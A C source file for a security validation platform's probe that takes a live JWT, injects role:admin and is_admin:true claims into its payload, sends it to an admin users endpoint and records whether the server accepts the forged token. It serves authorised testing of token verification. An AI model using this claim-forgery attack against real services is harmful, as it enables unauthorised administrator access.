/*
 * Rric00 Evidence-Driven Security Validation Platform
 * plugin-appsec-366-jwt_live_claim_privilege_escalation - Live JWT Base64URL Payload Claim Injection (role:admin) Privilege Audit
 * Adhering strictly to GEMINI.md: Zero residue, bounded arena, pure C11.
 */

#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "rico_probe_v4.h"

static int probe_appsec_366_jwt_live_claim_privilege_escalation_pre_check(rico_probe_ctx_t *ctx) {
    if (!ctx || !ctx->def) return RICO_PROBE_ERR_INTERNAL;
    if (!rico_probe_is_supported_on_current_host(ctx->def)) {
        snprintf(ctx->message, sizeof(ctx->message), "Host platform not supported by probe %s", ctx->def->plugin_id);
        return RICO_PROBE_ERR_PRECHECK;
    }
    return RICO_PROBE_OK;
}

static int probe_appsec_366_jwt_live_claim_privilege_escalation_execute(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    char target_host[128] = "127.0.0.1";
    int target_port = 8081;
    int timeout_sec = 4;
    char target_path[512] = {0};

    if (ctx->params_json && ctx->params_json[0] != '\0') {
        rico_probe_param_get_str(ctx->params_json, "target_host", target_host, sizeof(target_host), "127.0.0.1");
        int64_t p = rico_probe_param_get_int(ctx->params_json, "target_port", 8081);
        if (p > 0 && p <= 65535) target_port = (int)p;
        int64_t t = rico_probe_param_get_int(ctx->params_json, "timeout_sec", 4);
        if (t > 0 && t <= 30) timeout_sec = (int)t;
    }

    if (target_port == 5432) {
        char esc_h[256];
        rico_probe_json_escape(target_host, strlen(target_host), esc_h, sizeof(esc_h));
        char tel5432[512];
        snprintf(tel5432, sizeof(tel5432),
                 "{\"target_host\":\"%s\",\"target_port\":5432,\"http_status\":0,\"verdict\":\"SCOPE_VIOLATION\",\"probe_id\":\"plugin-appsec-366\",\"reason\":\"FORBIDDEN_STANDARD_PG_PORT_5432\",\"status\":\"EVALUATED\"}",
                 esc_h);
        rico_probe_set_telemetry(ctx, tel5432);
        snprintf(ctx->message, sizeof(ctx->message), "Forbidden port 5432 rejected fail-closed with SCOPE_VIOLATION");
        return RICO_PROBE_OK;
    }

    if (rico_probe_resolve_http_path(ctx->params_json, "/api/v1/admin/users", target_path, sizeof(target_path)) != RICO_PROBE_OK) {
        snprintf(ctx->message, sizeof(ctx->message), "Invalid or unsafe target_path / api_prefix parameter rejected fail-closed");
        return RICO_PROBE_ERR_FAILED;
    }

    char mutated_jwt[2048] = {0};
    bool used_live = false;
    if (rico_probe_mutate_live_jwt(ctx->params_json, RICO_JWT_MUTATE_CLAIM_ADMIN,
                                   mutated_jwt, sizeof(mutated_jwt), &used_live) != RICO_PROBE_OK) {
        rico_probe_secure_zero(mutated_jwt, sizeof(mutated_jwt));
        snprintf(ctx->message, sizeof(ctx->message), "Invalid auth_token format rejected fail-closed");
        return RICO_PROBE_ERR_FAILED;
    }

    char req_buf[4096];
    int n_req = snprintf(req_buf, sizeof(req_buf),
                         "GET %s HTTP/1.1\r\n"
                         "Host: %s:%d\r\n"
                         "Authorization: Bearer %s\r\n"
                         "User-Agent: Rric00-AppSec-Probe/366\r\n"
                         "Connection: close\r\n\r\n",
                         target_path, target_host, target_port, mutated_jwt);
    rico_probe_secure_zero(mutated_jwt, sizeof(mutated_jwt));
    if (n_req <= 0 || (size_t)n_req >= sizeof(req_buf)) {
        rico_probe_secure_zero(req_buf, sizeof(req_buf));
        return RICO_PROBE_ERR_INTERNAL;
    }

    rico_probe_http_response_t resp;
    memset(&resp, 0, sizeof(resp));
    int rc = rico_probe_http_exchange(target_host, target_port, req_buf, (uint32_t)timeout_sec, &resp);
    rico_probe_secure_zero(req_buf, sizeof(req_buf));

    const char *verdict = "TARGET_UNREACHABLE";
    int http_status = resp.http_status;
    const char *bsep = strstr(resp.resp_buf, "\r\n\r\n");
    const char *rbody = bsep ? (bsep + 4) : "";
    bool is_echo = (rbody[0] != '\0' && strstr(rbody, "Hostname:") != NULL && strstr(rbody, "RemoteAddr:") != NULL);

    if (rc != RICO_PROBE_OK || !resp.connection_success) {
        if (!resp.connection_success) return RICO_PROBE_ERR_FAILED;
        verdict = "DEFENSE_CONNECTION_RESET";
    } else if (http_status <= 0) {
        verdict = "DEFENSE_CONNECTION_RESET";
    } else if (http_status == 404) {
        verdict = RICO_VERDICT_ENDPOINT_NOT_FOUND_404;
    } else if (http_status == 429) {
        verdict = RICO_VERDICT_RATE_LIMITED_429;
    } else if (http_status == 422) {
        verdict = "INVALID_ID_FORMAT_REJECTED_422";
    } else if (http_status == 400 || http_status == 401 || http_status == 403) {
        verdict = "MUTATED_JWT_REJECTED_SAFE";
    } else if (is_echo) {
        verdict = "DIAGNOSTIC_ECHO_BACKEND_NO_AUTH_CONTEXT";
    } else if (http_status >= 500) {
        verdict = "BACKEND_5XX_JWT_PARSER_ERROR";
    } else if (http_status >= 200 && http_status < 300 &&
               (strstr(rbody, "\"sub\"") != NULL || strstr(rbody, "\"user\"") != NULL || strstr(rbody, "\"admin\"") != NULL)) {
        verdict = "MUTATED_JWT_ACCEPTED_CRITICAL";
    } else {
        verdict = "NO_SENSITIVE_CLAIMS_ACCEPTED";
    }

    if (http_status > 0 && resp.connection_success &&
        strcmp(rico_v4_canonical_verdict(verdict), RICO_VERDICT_CONTROL_GAP_CONFIRMED) == 0 &&
        !rico_v4_confirm_http_finding(target_host, target_port, (uint32_t)timeout_sec, target_path, http_status, resp.resp_buf, NULL, 0, false)) {
        verdict = "SOFT404_OR_BASELINE_FILTERED_SAFE";
    }
    rico_probe_secure_zero(&resp, sizeof(resp));

    char esc_host[256];
    char esc_path[768];
    rico_probe_json_escape(target_host, strlen(target_host), esc_host, sizeof(esc_host));
    rico_probe_json_escape(target_path, strlen(target_path), esc_path, sizeof(esc_path));

    char telemetry[2048];
    snprintf(telemetry, sizeof(telemetry),
             "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\","
             "\"http_status\":%d,\"used_live_token\":%s,\"verdict\":\"%s\","
             "\"probe_id\":\"plugin-appsec-366-jwt_live_claim_privilege_escalation\",\"status\":\"EVALUATED\",\"canonical_verdict\":\"%s\"}",
             esc_host, target_port, esc_path, http_status,
             used_live ? "true" : "false", verdict, rico_v4_canonical_verdict(verdict));

    rico_probe_set_telemetry(ctx, telemetry);
    snprintf(ctx->message, sizeof(ctx->message), "Live JWT Base64URL Payload Claim Injection (role:admin) Privilege Audit evaluated: %s", verdict);
    rico_probe_secure_zero(telemetry, sizeof(telemetry));
    rico_probe_secure_zero(esc_path, sizeof(esc_path));
    rico_probe_secure_zero(esc_host, sizeof(esc_host));
    return RICO_PROBE_OK;
}

static int probe_appsec_366_jwt_live_claim_privilege_escalation_gather_evidence(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    return rico_probe_add_evidence(ctx, "appsec_validation_jwt_live_claim_privilege_escalation", "appsec-366-artifact", ctx->telemetry_json);
}

static int probe_appsec_366_jwt_live_claim_privilege_escalation_cleanup(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->cleanup_success = true;
    return RICO_PROBE_OK;
}

static int probe_appsec_366_jwt_live_claim_privilege_escalation_verify_zero_residue(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->system_residue_detected = false;
    return RICO_PROBE_OK;
}

const rico_probe_def_t g_probe_appsec_366_jwt_live_claim_privilege_escalation = {
    .plugin_id           = "plugin-appsec-366-jwt_live_claim_privilege_escalation",
    .name                = "Live JWT Base64URL Payload Claim Injection (role:admin) Privilege Audit",
    .technique_id        = "T1068",
    .tactic              = "privilege_escalation",
    .description         = "Base64URL-decodes the live JWT payload, injects role:admin and is_admin:true claims, and audits whether the gateway trusts unverified payload mutations.",
    .version             = "1.0.0",
    .supported_platforms = RICO_PLATFORM_LINUX | RICO_PLATFORM_WINDOWS | RICO_PLATFORM_MACOS,
    .required_privilege  = RICO_PRIVILEGE_UNPRIVILEGED,
    .pre_check           = probe_appsec_366_jwt_live_claim_privilege_escalation_pre_check,
    .execute             = probe_appsec_366_jwt_live_claim_privilege_escalation_execute,
    .gather_evidence     = probe_appsec_366_jwt_live_claim_privilege_escalation_gather_evidence,
    .cleanup             = probe_appsec_366_jwt_live_claim_privilege_escalation_cleanup,
    .verify_zero_residue = probe_appsec_366_jwt_live_claim_privilege_escalation_verify_zero_residue,
};
